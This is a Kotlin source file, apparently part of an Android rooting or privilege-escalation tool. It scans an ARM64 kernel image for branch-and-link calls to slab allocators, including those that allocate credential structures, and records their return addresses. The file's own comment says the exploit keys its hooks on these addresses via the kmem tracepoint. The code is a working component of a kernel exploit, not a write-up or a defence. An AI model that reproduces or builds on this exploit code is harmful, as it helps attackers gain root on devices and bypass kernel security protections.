package com.uarelevate.app.elevate

import com.uarelevate.app.boot.Bin
import com.uarelevate.app.boot.ByteSearch
import com.uarelevate.app.boot.BtfParser
import com.uarelevate.app.boot.KallsymsParser
import com.uarelevate.app.boot.BootImage
import com.uarelevate.app.boot.BootImageLoader
import com.uarelevate.app.boot.VendorBootParser

/**
 * Finds the `bl <allocator>` return address inside a kernel function. These
 * return addresses are what the kmem tracepoint reports, so the exploit keys
 * its hooks on `site & 0x1fffff`.
 */
internal object AllocSiteScanner {

    data class Site(
        val siteAddress: Long,
        val targetName: String,
    ) {
        val low21: Long get() = siteAddress and 0x1FFFFF
    }

    fun find(
        data: ByteArray,
        imageBase: Long,
        functionAddress: Long,
        namesByAddress: Map<Long, String>,
        matcher: (String) -> Boolean,
        maxScan: Int = 0x800,
    ): Site? {
        val functionOffset = functionAddress - imageBase
        if (functionOffset < 0 || functionOffset >= data.size) return null
        var i = 0
        while (i < maxScan) {
            val at = functionOffset.toInt() + i
            if (at + 4 > data.size) return null
            val word = Bin.u32(data, at)
            if ((word and 0xFC000000.toInt()) == 0x94000000.toInt()) {
                // imm26 is signed; keep the sign when scaling by 4.
                val immediate = (word shl 6) shr 6
                val target = functionAddress + i + immediate.toLong() * 4L
                val name = namesByAddress[target]
                if (name != null && matcher(name)) {
                    return Site(functionAddress + i + 4L, name)
                }
            }
            i += 4
        }
        return null
    }

    fun isCredAllocator(name: String): Boolean =
        name.startsWith("kmem_cache_alloc") ||
            name.startsWith("__kmem_cache_alloc") ||
            name.startsWith("__kmalloc") ||
            name.startsWith("kmalloc") ||
            name.startsWith("kzalloc")

    fun isCacheAllocator(name: String): Boolean =
        name.startsWith("kmem_cache_alloc") || name.startsWith("__kmem_cache_alloc")
}
